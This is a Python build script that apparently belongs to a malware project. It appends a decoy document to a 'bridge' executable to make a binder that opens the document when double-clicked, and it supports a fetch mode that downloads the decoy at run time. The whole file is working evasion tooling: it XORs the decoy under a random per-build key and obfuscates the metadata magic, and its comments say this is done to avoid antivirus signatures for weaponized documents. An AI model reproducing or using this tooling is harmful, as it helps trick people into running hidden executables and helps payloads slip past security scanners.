#!/usr/bin/env python3
"""append_binder_meta.py — package a bridge exe into a binder.

Layout: [bridge PE][decoy bytes][zero padding][BinderMeta 560 bytes]
  meta = "BINDBIND" + u64 decoyOffset + u64 decoySize + u64 res + u64 res
         + decoyName (utf-16-le, MAX_PATH wchar space)

The bridge reads the meta from its own tail at runtime (see
src/binder/binder_main.cpp). Decoy is capped at 64 MB — the runtime ceiling.

Usage:
  python tools/append_binder_meta.py --bridge bridge.exe --decoy doc.docx \
      --out binder.exe [--pad 256000]
"""

import argparse
import os
import random
import struct

META_SIZE = 560
MAX_DECOY_BYTES = 64 * 1024 * 1024


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bridge", required=True, help="compiled bridge exe")
    ap.add_argument("--decoy", default=None, help="document that opens on double-click")
    ap.add_argument("--name", default=None, help="decoy display name (fetch mode, no --decoy)")
    ap.add_argument("--out", required=True)
    ap.add_argument("--pad", type=int, default=0, help="zero padding between decoy and meta")
    args = ap.parse_args()

    bridge = open(args.bridge, "rb").read()
    if args.decoy:
        decoy = open(args.decoy, "rb").read()
        decoy_name = os.path.basename(args.decoy)
    else:
        # Fetch mode: no document bytes in the PE, only the name the bridge
        # writes when it downloads the decoy at run time.
        decoy = b""
        decoy_name = args.name or "document"
        if not args.name:
            raise SystemExit("[!] fetch mode needs --name (the decoy filename)")
    if len(decoy) > MAX_DECOY_BYTES:
        raise SystemExit(f"[!] decoy too large: {len(decoy)} > {MAX_DECOY_BYTES}")

    decoy_off = len(bridge) if decoy else 0

    # Magic is stored obfuscated (the bridge compares it raw): a plain
    # "BINDBIND" in the overlay is a free signature for scanners.
    # Decoy is stored XOR'd under a per-build key (reserved0): raw PDF/OLE
    # bytes embedded in a PE are the weaponized-document shape scanners key
    # on. The bridge decodes it before writing the file.
    xor_key = random.randrange(1, 256) if decoy else 0
    if decoy:
        decoy = bytes(b ^ xor_key for b in decoy)
    meta = bytes(b ^ 0x5A for b in b"BINDBIND") + struct.pack("<QQQQ", decoy_off, len(decoy), xor_key, 0)
    encoded = decoy_name.encode("utf-16-le")[:518]
    meta += encoded + b"\x00" * (520 - len(encoded))
    assert len(meta) == META_SIZE, f"meta size {len(meta)} != {META_SIZE}"

    padding = b"\x00" * max(0, args.pad)

    with open(args.out, "wb") as f:
        f.write(bridge)
        f.write(decoy)
        f.write(padding)
        f.write(meta)
    print(f"[+] {args.out}: {os.path.getsize(args.out)} bytes "
          f"(bridge {len(bridge)}, decoy {len(decoy)}, pad {len(padding)})")


if __name__ == "__main__":
    main()
